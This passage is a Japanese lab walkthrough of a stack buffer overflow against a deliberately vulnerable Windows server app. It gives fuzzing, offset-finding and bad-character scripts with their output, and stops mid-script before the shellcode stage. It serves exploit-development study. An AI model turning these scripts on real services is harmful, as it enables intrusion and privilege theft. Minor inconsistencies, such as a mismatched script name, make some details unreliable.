# Buffer Over Flow

**Date:** 2023-05-16 17:53:00

Windows7上で稼働する意図的にバッファオーバーフローの脆弱性をもたせたサーバーアプリからAdministrator権限を取る。

### シチュエーション

- 世の中で公開されているWindows用のサーバーアプリがあると仮定（これは意図的に作ったもの）。
- サーバーアプリは実行ファイルとして公開されており、ソースコードは公開されていない。
- サーバーアプリをダウンロードしてきて、ローカルのWindows上でサーバーとして起動する。
- サーバーに接続するクライアントにはKaliを使用する。
- この状況でサーバーアプリの管理者権限を取得するためのシェルコードを作成する。

![](./images/2023_05_8169c289.png)

### 環境

- Windows7 Home 32bit（IP: 10.10.180.248）
  - Immunity Debugger v1.85
  - mona 2.0 r605
  - python 2.7.1
  - 脆弱性のあるサーバーアプリ

<!-- -->

- Kali（IP: 10.6.65.109）
  - python 3.11.2

### 今回何をしたいか？

シェルコードを実行させるために、EIPの書換と、スタックの書き換えを行ないます。

**レジスター**

- EIPに、メモリ内にESPを指すJMP命令が存在するアドレスを入れる。このアドレスはImunitty Debuggerを使用して後ほど探します。
- 「JMP ESP」命令とは、EIPをESPの値に設定する命令。
- コレが実行される事により、ESPの処理が実行される。

**スタック**

- EIPの内容を上記の様に書き換えると同時に、スタックを以下の状態に書き換える。
- NOP命令から始まるシェルコードが、スタックのTOP（要はESP）から入っているようにする。

![](./images/2023_05_ffa6bb0f.png)

### 手順

1.  サーバーアプリを起動してKali（クライアント）から疎通と動作の確認
2.  Immunity DebuggerのMonaの初期化
3.  Kaliから適当な長い文字列を送信してオーバーフローするオフセットの確認
4.  シェルコードを作成する際にサーバーのメモリ上で使用することが出来ないバイナリの整理
5.  使用する事が出来ないバイナリを使用しないで、シェルコードを作成
6.  シェルコードを実行させるために、EIPにJMP ESPの命令のアドレスをセット
7.  NOPの設定
8.  Administrator権限をKali上から奪取

### 1. サーバーアプリを起動してKali（クライアント）から疎通と動作の確認

1.  Windows上でImmunity Debuggerを開らく。
2.  そこにサーバーアプリの実行ファイルをドラッグアンドドロップ。
3.  Immunity Debuggerでサーバーアプリを実行（再生ボタン）。
4.  そうするとコンソール上にメッセージが出て、Port 1337で入力を受け付けていることが解る。

![](./images/2023_05_161eb5ea.png)

次にKali側から、サーバーに接続して動作確認をして見る。

```
$ nc -vn 10.10.180.248 1337     

(UNKNOWN) [10.10.180.248] 1337 (?) open                                                                                                       
Welcome to OSCP Vulnerable Server! Enter HELP for help. 
```

つながった。HELPコマンドを打てと言っている。

```
HELP                                                                                                                                          
Valid Commands:                                                                                                                               
HELP                                                                                                                                          
OVERFLOW1 [value]                                                                                                                             
OVERFLOW2 [value]                                                                                                                             
OVERFLOW3 [value]                                                                                                                             
OVERFLOW4 [value]                                                                                                                             
OVERFLOW5 [value]                                                                                                                             
OVERFLOW6 [value]                                                                                                                             
OVERFLOW7 [value]                                                                                                                             
OVERFLOW8 [value]                                                                                                                             
OVERFLOW9 [value]                                                                                                                             
OVERFLOW10 [value]                                                                                                                            
EXIT              
```

このサーバで使えるコマンド一覧が出てきた。

ちなみに、Windows側でのサーバーアプリのコンソールにはこんな感じのメッセージが出ている。

![](./images/2023_05_b24190a1.png)

レシーブしてますよってことですね。

Kali側でコマンドを打つ。

```
OVERFLOW1 test
OVERFLOW1 COMPLETE
```

OVERFLOW1 testと入力したらコンプリートしたよってメッセージが返ってきた。

何をしているアプリなのかはわからないが、クライアントからネットワーク越しに文字を受け付けているということが解ったので十分です。

### 2. Immunity DebuggerのMonaの初期化

サーバーアプリのバイナリ解析は、Immunity DebuggerとプラグインのMonaを使用していきます。ここで、Monaの作業フォルダの初期化をしておきましょう。

Immunity Debuggerを開き以下のコマンドを打ちます。

```
!mona config -set workingfolder c:\mona\%p
```

![](./images/2023_05_c94c5300.png)

そうすると以下のように、作業ホルダが設定されます。

![](./images/2023_05_c0aa096f.png)

コレで初期化は完了です。

### 3. Kaliから適当な長い文字列を送信してオーバーフローするオフセットの確認

何文字送ったらオーバーフローするか確認をします。

fuzzer.py

```
#!/usr/bin/env python3

import socket, time, sys

ip = "10.10.180.248"

port = 1337
timeout = 5
prefix = "OVERFLOW1 "

string = prefix + "A" * 100

while True:
  try:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
      s.settimeout(timeout)
      s.connect((ip, port))
      s.recv(1024)
      print("Fuzzing with {} bytes".format(len(string) - len(prefix)))
      s.send(bytes(string, "latin-1"))
      s.recv(1024)
  except:
    print("Fuzzing crashed at {} bytes".format(len(string) - len(prefix)))
    sys.exit(0)
  string += 100 * "A"
  time.sleep(1)
```

Windows側のImmunity Debuggerでサーバーアプリを再起動して、Kaliからスクリプトを実行します。

```
$ python3 fuzzer.py                                                                                                                      
Fuzzing with 100 bytes
Fuzzing with 200 bytes
Fuzzing with 300 bytes
Fuzzing with 400 bytes
Fuzzing with 500 bytes
Fuzzing with 600 bytes
Fuzzing with 700 bytes
Fuzzing with 800 bytes
Fuzzing with 900 bytes
Fuzzing with 1000 bytes
Fuzzing with 1100 bytes
Fuzzing with 1200 bytes
Fuzzing with 1300 bytes
Fuzzing with 1400 bytes
Fuzzing with 1500 bytes
Fuzzing with 1600 bytes
Fuzzing with 1700 bytes
Fuzzing with 1800 bytes
Fuzzing with 1900 bytes
Fuzzing with 2000 bytes
Fuzzing crashed at 2000 bytes
```

1900bytesまではOKで、2000bytesでエラーが出ました。

Windows側はこんな感じ。

![](./images/2023_05_8cd62153.png)

EIPが、41414141（AAAA）に書き換わっています。また、スタックの中身もいい感じで、AAAAになっています。

しかしこのままでは、どのAAAがEIPやスタックに入っているかが解かりません。サーバー送った文字列（AAAAの連続）の何文字目が、EIPであるかのオフセット値を調べていきます。

今回はAだけではなくてパターン化された文字を作成します。

```
msf-pattern_create.rb -l 2400
```

2400は、1つ前のfuzzer.pyを実行した際に、2000byteでオーバーフローしていました。その数よりも多めに設定をしています。

そうすると以下の文字列が生成されます。

```
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2Bh3Bh4Bh5Bh6Bh7Bh8Bh9Bi0Bi1Bi2Bi3Bi4Bi5Bi6Bi7Bi8Bi9Bj0Bj1Bj2Bj3Bj4Bj5Bj6Bj7Bj8Bj9Bk0Bk1Bk2Bk3Bk4Bk5Bk6Bk7Bk8Bk9Bl0Bl1Bl2Bl3Bl4Bl5Bl6Bl7Bl8Bl9Bm0Bm1Bm2Bm3Bm4Bm5Bm6Bm7Bm8Bm9Bn0Bn1Bn2Bn3Bn4Bn5Bn6Bn7Bn8Bn9Bo0Bo1Bo2Bo3Bo4Bo5Bo6Bo7Bo8Bo9Bp0Bp1Bp2Bp3Bp4Bp5Bp6Bp7Bp8Bp9Bq0Bq1Bq2Bq3Bq4Bq5Bq6Bq7Bq8Bq9Br0Br1Br2Br3Br4Br5Br6Br7Br8Br9Bs0Bs1Bs2Bs3Bs4Bs5Bs6Bs7Bs8Bs9Bt0Bt1Bt2Bt3Bt4Bt5Bt6Bt7Bt8Bt9Bu0Bu1Bu2Bu3Bu4Bu5Bu6Bu7Bu8Bu9Bv0Bv1Bv2Bv3Bv4Bv5Bv6Bv7Bv8Bv9Bw0Bw1Bw2Bw3Bw4Bw5Bw6Bw7Bw8Bw9Bx0Bx1Bx2Bx3Bx4Bx5Bx6Bx7Bx8Bx9By0By1By2By3By4By5By6By7By8By9Bz0Bz1Bz2Bz3Bz4Bz5Bz6Bz7Bz8Bz9Ca0Ca1Ca2Ca3Ca4Ca5Ca6Ca7Ca8Ca9Cb0Cb1Cb2Cb3Cb4Cb5Cb6Cb7Cb8Cb9Cc0Cc1Cc2Cc3Cc4Cc5Cc6Cc7Cc8Cc9Cd0Cd1Cd2Cd3Cd4Cd5Cd6Cd7Cd8Cd9Ce0Ce1Ce2Ce3Ce4Ce5Ce6Ce7Ce8Ce9Cf0Cf1Cf2Cf3Cf4Cf5Cf6Cf7Cf8Cf9Cg0Cg1Cg2Cg3Cg4Cg5Cg6Cg7Cg8Cg9Ch0Ch1Ch2Ch3Ch4Ch5Ch6Ch7Ch8Ch9Ci0Ci1Ci2Ci3Ci4Ci5Ci6Ci7Ci8Ci9Cj0Cj1Cj2Cj3Cj4Cj5Cj6Cj7Cj8Cj9Ck0Ck1Ck2Ck3Ck4Ck5Ck6Ck7Ck8Ck9Cl0Cl1Cl2Cl3Cl4Cl5Cl6Cl7Cl8Cl9Cm0Cm1Cm2Cm3Cm4Cm5Cm6Cm7Cm8Cm9Cn0Cn1Cn2Cn3Cn4Cn5Cn6Cn7Cn8Cn9Co0Co1Co2Co3Co4Co5Co6Co7Co8Co9Cp0Cp1Cp2Cp3Cp4Cp5Cp6Cp7Cp8Cp9Cq0Cq1Cq2Cq3Cq4Cq5Cq6Cq7Cq8Cq9Cr0Cr1Cr2Cr3Cr4Cr5Cr6Cr7Cr8Cr9Cs0Cs1Cs2Cs3Cs4Cs5Cs6Cs7Cs8Cs9Ct0Ct1Ct2Ct3Ct4Ct5Ct6Ct7Ct8Ct9Cu0Cu1Cu2Cu3Cu4Cu5Cu6Cu7Cu8Cu9Cv0Cv1Cv2Cv3Cv4Cv5Cv6Cv7Cv8Cv9Cw0Cw1Cw2Cw3Cw4Cw5Cw6Cw7Cw8Cw9Cx0Cx1Cx2Cx3Cx4Cx5Cx6Cx7Cx8Cx9Cy0Cy1Cy2Cy3Cy4Cy5Cy6Cy7Cy8Cy9Cz0Cz1Cz2Cz3Cz4Cz5Cz6Cz7Cz8Cz9Da0Da1Da2Da3Da4Da5Da6Da7Da8Da9Db0Db1Db2Db3Db4Db5Db6Db7Db8Db9
```

コレを使い以下のようなコード（offset.py）を作ります。

```
#!/usr/bin/env python3

import socket

ip = '10.10.180.248'
port = 1337

pattern = 'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2Bh3Bh4Bh5Bh6Bh7Bh8Bh9Bi0Bi1Bi2Bi3Bi4Bi5Bi6Bi7Bi8Bi9Bj0Bj1Bj2Bj3Bj4Bj5Bj6Bj7Bj8Bj9Bk0Bk1Bk2Bk3Bk4Bk5Bk6Bk7Bk8Bk9Bl0Bl1Bl2Bl3Bl4Bl5Bl6Bl7Bl8Bl9Bm0Bm1Bm2Bm3Bm4Bm5Bm6Bm7Bm8Bm9Bn0Bn1Bn2Bn3Bn4Bn5Bn6Bn7Bn8Bn9Bo0Bo1Bo2Bo3Bo4Bo5Bo6Bo7Bo8Bo9Bp0Bp1Bp2Bp3Bp4Bp5Bp6Bp7Bp8Bp9Bq0Bq1Bq2Bq3Bq4Bq5Bq6Bq7Bq8Bq9Br0Br1Br2Br3Br4Br5Br6Br7Br8Br9Bs0Bs1Bs2Bs3Bs4Bs5Bs6Bs7Bs8Bs9Bt0Bt1Bt2Bt3Bt4Bt5Bt6Bt7Bt8Bt9Bu0Bu1Bu2Bu3Bu4Bu5Bu6Bu7Bu8Bu9Bv0Bv1Bv2Bv3Bv4Bv5Bv6Bv7Bv8Bv9Bw0Bw1Bw2Bw3Bw4Bw5Bw6Bw7Bw8Bw9Bx0Bx1Bx2Bx3Bx4Bx5Bx6Bx7Bx8Bx9By0By1By2By3By4By5By6By7By8By9Bz0Bz1Bz2Bz3Bz4Bz5Bz6Bz7Bz8Bz9Ca0Ca1Ca2Ca3Ca4Ca5Ca6Ca7Ca8Ca9Cb0Cb1Cb2Cb3Cb4Cb5Cb6Cb7Cb8Cb9Cc0Cc1Cc2Cc3Cc4Cc5Cc6Cc7Cc8Cc9Cd0Cd1Cd2Cd3Cd4Cd5Cd6Cd7Cd8Cd9Ce0Ce1Ce2Ce3Ce4Ce5Ce6Ce7Ce8Ce9Cf0Cf1Cf2Cf3Cf4Cf5Cf6Cf7Cf8Cf9Cg0Cg1Cg2Cg3Cg4Cg5Cg6Cg7Cg8Cg9Ch0Ch1Ch2Ch3Ch4Ch5Ch6Ch7Ch8Ch9Ci0Ci1Ci2Ci3Ci4Ci5Ci6Ci7Ci8Ci9Cj0Cj1Cj2Cj3Cj4Cj5Cj6Cj7Cj8Cj9Ck0Ck1Ck2Ck3Ck4Ck5Ck6Ck7Ck8Ck9Cl0Cl1Cl2Cl3Cl4Cl5Cl6Cl7Cl8Cl9Cm0Cm1Cm2Cm3Cm4Cm5Cm6Cm7Cm8Cm9Cn0Cn1Cn2Cn3Cn4Cn5Cn6Cn7Cn8Cn9Co0Co1Co2Co3Co4Co5Co6Co7Co8Co9Cp0Cp1Cp2Cp3Cp4Cp5Cp6Cp7Cp8Cp9Cq0Cq1Cq2Cq3Cq4Cq5Cq6Cq7Cq8Cq9Cr0Cr1Cr2Cr3Cr4Cr5Cr6Cr7Cr8Cr9Cs0Cs1Cs2Cs3Cs4Cs5Cs6Cs7Cs8Cs9Ct0Ct1Ct2Ct3Ct4Ct5Ct6Ct7Ct8Ct9Cu0Cu1Cu2Cu3Cu4Cu5Cu6Cu7Cu8Cu9Cv0Cv1Cv2Cv3Cv4Cv5Cv6Cv7Cv8Cv9Cw0Cw1Cw2Cw3Cw4Cw5Cw6Cw7Cw8Cw9Cx0Cx1Cx2Cx3Cx4Cx5Cx6Cx7Cx8Cx9Cy0Cy1Cy2Cy3Cy4Cy5Cy'

string = "OVERFLOW1 " + pattern

with socket.socket() as s:
    s.connect((ip, port))
    print("sending pattern")
    s.send(bytes(string, 'latin-1'))
```

実行します。

```
$ python3 offset.py
```

Immunity Debuggerではレジスタが以下のようになりました。

![](./images/2023_05_c5d57971.png)

「6F43396E」と入っていますね。bytesで送っているのでこれは１６進数です。それぞれASCIIコードで確認をしています。

https://www.k-cube.co.jp/wakaba/server/ascii_code.html

そうすると、以下のキャラクタになっています。

6F = o、43 = C、39 = 9、6E = n

「oC9n」ですね。しかしこれはリトルエイディアンでバイトが逆になっているので、「n9Co」と読みます。この文字列が先程生成した文字列の何処かにあるはずです。

目で探すのは面倒なので、以下のコマンドで省略します。

```
$ msf-pattern_offset -l 2400 -q 6F43396E                                 
[*] Exact match at offset 1978
```

オフセット値が、「1978」であると一発で解ります。

では、実際にオフセットを使用して、ESIに狙った文字が入るかを試してみます。

以下に、「badchars.py」を用意しました。

```
#!/usr/bin/env python3

import socket

ip = "10.10.180.248"
port = 1337

string = "OVERFLOW1 " + 1978*"A" + 4*"B"

with socket.socket() as s:
    s.connect((ip, port))
    print("sending pattern")
    s.send(bytes(string, 'latin-1'))
```

これは、サーバーに向けて、「OVERFLOW1 AAAAA・・（全部で1978回）・・AAAABBBB」と言う文字列を送ります。

実行。

```
python3 badchars.py
```

Immunity Debuggerでは以下のように表示されています。

![](./images/2023_05_a26953dc.png)

意図したとおり、オフセットをAで埋め尽くして、EIPに、42424242（BBBB）が入りました。本来ここには、アプリが使用するメモリ上に存在するJMP ESP命令が存在するアドレスを入れますが、今はコレでいいです。

### 4. シェルコードを作成する際にサーバーのメモリ上で使用することが出来ないバイナリの整理

サーバー上で実行させるシェルコードのクラフトに入ります。

- シェルコードはバイナリです。
- しかしPCのメモリ上では使用できないバイトが有ります。例えば、\x00（NULLバイト）とか。
- この様な使用できないバイトをシェルコードに含めてしまうと、シェルコードとして機能しません。
- 今回対象のサーバーアプリではどの様なバイトが使用できないかを確認して、シェルコードを作る際に除外する必要が有ります。

ここでの作業の流れは、サーバーアプリのメモリ上で使用できないバイトを調べることです。手順はこんな感じです。

1.  Monaで、サーバーアプリ上で使用できるバイト一覧の表を作りMonaの作業フォルダに保存する。
2.  Kaliで、全バイトの組合せを作成してそれをサーバーに送る。
3.  Monaでスタックの中からKaliが送ったバイト列と、1で作成したサーバーアプリ上で使用できるバイト一覧を比較して、使えない文字を調査する。

ではまず、Monaを使用して使用できるバイト一覧を作成します。

以下のコマンドを実行します。

```
!mona bytearray -b "\x00"
```

\x00はNULLバイトです。NULLバイトはそもそも使用で来ないので、「-b」オプションを使用して一覧から省きます。

![](./images/2023_05_5d5f3194.png)

そうすると最初に作成したMonaの作業フォルダにテーブルが作成されます。今回の場合は、「 C:\mona」の中です。

![](./images/2023_05_63edda06.png)

bytearray.txtの中身はこんな感じ

![](./images/2023_05_7be1888b.png)

とりあえず最初のバイト列の雛形は作成できました。次はKaliで同じ文字列を作成して、サーバーに送りつけてみます。

「create.py」を用意します。

```
#!/usr/bin/env python3

from __future__ import print_function
bad = "00".split()

print("badchars = ", end='')
for x in range(1, 256):
    if "{:02x}".format(x) not in bad:
        print("\\x" + "{:02x}".format(x), end='')

print("\n\nfor mona")
for byte in bad:
    print("\\x{}".format(byte), end='')
print()
```

4行目のbadには、そもそも使えないと解っている「\x00」を省くように指定しています。

実行します。

```
$ python3 create2.py                                                                                                                     
badchars = \x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff

for mona
\x00
```

下に表示されている「for mona」は、使用できないバイトです。

このbadcharsを先程の「badchars.py」を開き貼り付けます。

```
#!/usr/bin/env python3

import socket

ip = '10.10.180.248'
port = 1337

badchar = "\x01\x02\x03\x04\x05\x06\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff"

string = "OVERFLOW1 " + 1978*"A" + 4*"B" + badchar

with socket.socket() as s:
    s.connect((ip, port))
    print("sending pattern")
    s.send(bytes(string, 'latin-1'))
```

また、太文字の「 + badchar」も追加しています。

実行します。

```
$ python3 badchars.py
```

Immunity Debuggerは以下のようになりました。ESPの中身を「Fllow in Dump」で見てみます。

![](./images/2023_05_bfc035e8.png)

そうするとスタックのTOPから先程送ったバイト列が入っています。（\x01\x02\x03\x04\\・・・）

![](./images/2023_05_5bf4f76e.png)

ではここでKaliから送ったバイト列が文字化け（違う文字になってしまってないか？）を確認します。以下のコマンドを打ちます。

```
!mona compare -f C:\mona\oscp\bytearray.bin -a esp
```

-fで指定したファイル（先ほど作成した初期値の一覧）と、-a で指定したアドレスの内容（今回はespと名前を指定）を比較して壊れてしまっている文字が無いかを確認します。

![](./images/2023_05_257d7c47.png)

結果は、右下のように、「00 07 08 2e 2f a0 a1」が壊れたと言っています。上の表を見るとたしかに、Fileでは「07」となっているバイトがメモリ上では「0a」になっています。これは「07」は壊れてしまた＝使えないと言う意味です。他のバイトも同様に確認ができます。

実際にメモリ上でもどうなっているか見てみます。

![](./images/2023_05_2399dc67.png)

確かに「07」と入っているべきところに、「0A」となっています。おかしいです。

では、実際にシェルコードを作成する時にこの文字列を使用しないようにすればいいわけですが、ここで非常に重要なクセ（ポイント）があります。もう1度上のキャプチャのテーブルの方を見て下さい。

08も壊れている様に見えます。

しかし、これは1つ前の07のせいで壊れている可能性が高いということです。同様に「2f」と「a1」もセーフの可能性が有ります。

試しに、「08」「2f」「a1」はセーフ。悪い文字は1つ手前の「07」「2e」「a0」と仮定して、先程のcreate.pyから除外して新たに文字列を作成してみます。

create.pyを以下のように書き換えます。

```
#!/usr/bin/env python3

from __future__ import print_function
bad = "00 07 2e a0".split()

print("badchars = ", end='')
for x in range(1, 256):
    if "{:02x}".format(x) not in bad:
        print("\\x" + "{:02x}".format(x), end='')

print("\n\nfor mona")
for byte in bad:
    print("\\x{}".format(byte), end='')
print()
```

実行します。

```
badchars = \x01\x02\x03\x04\x05\x06\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff

for mona
\x00\x07\x2e\xa0
```

for monaに出ている文字が除外した文字です。この文字列をコピーして、「badchars.py」のbadcharにセットします。

```
#!/usr/bin/env python3

import socket

ip = '10.10.180.248'
port = 1337

